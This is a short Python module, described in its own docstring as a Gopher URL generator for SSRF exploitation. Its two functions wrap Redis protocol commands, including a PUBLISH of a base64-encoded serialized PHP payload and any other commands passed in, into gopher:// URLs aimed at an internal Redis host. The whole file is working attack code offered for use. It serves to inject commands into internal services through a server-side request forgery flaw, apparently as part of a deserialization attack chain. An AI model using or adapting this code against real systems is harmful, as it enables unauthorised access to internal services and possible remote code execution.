"""Gopher URL generator for SSRF exploitation"""
import urllib.parse
import base64

def build_gopher_url(redis_host, redis_port, channel, payload):
    """
    Build Gopher URL for Redis SSRF exploitation
    
    Args:
        redis_host: Internal Redis host (e.g., 127.0.0.1)
        redis_port: Internal Redis port (default: 6379)
        channel: Redis PubSub channel
        payload: Serialized PHP payload (bytes)
    
    Returns:
        Gopher URL string
    """
    # Encode payload to base64 for safe transmission
    payload_b64 = base64.b64encode(payload).decode("ascii")
    
    # Build Redis PUBLISH command
    redis_cmd = (
        f"*3\r\n"
        f"$7\r\n"
        f"PUBLISH\r\n"
        f"${len(channel)}\r\n"
        f"{channel}\r\n"
        f"${len(payload_b64)}\r\n"
        f"{payload_b64}\r\n"
    )
    
    # URL encode for Gopher
    encoded_cmd = urllib.parse.quote(redis_cmd, safe="")
    
    # Build Gopher URL
    gopher_url = f"gopher://{redis_host}:{redis_port}/_{encoded_cmd}"
    
    return gopher_url

def build_gopher_multi_command(redis_host, redis_port, commands):
    """Build Gopher URL with multiple Redis commands"""
    redis_cmds = ""
    for cmd in commands:
        parts = cmd.split()
        redis_cmds += f"*{len(parts)}\r\n"
        for part in parts:
            redis_cmds += f"${len(part)}\r\n{part}\r\n"
    
    encoded_cmd = urllib.parse.quote(redis_cmds, safe="")
    return f"gopher://{redis_host}:{redis_port}/_{encoded_cmd}"
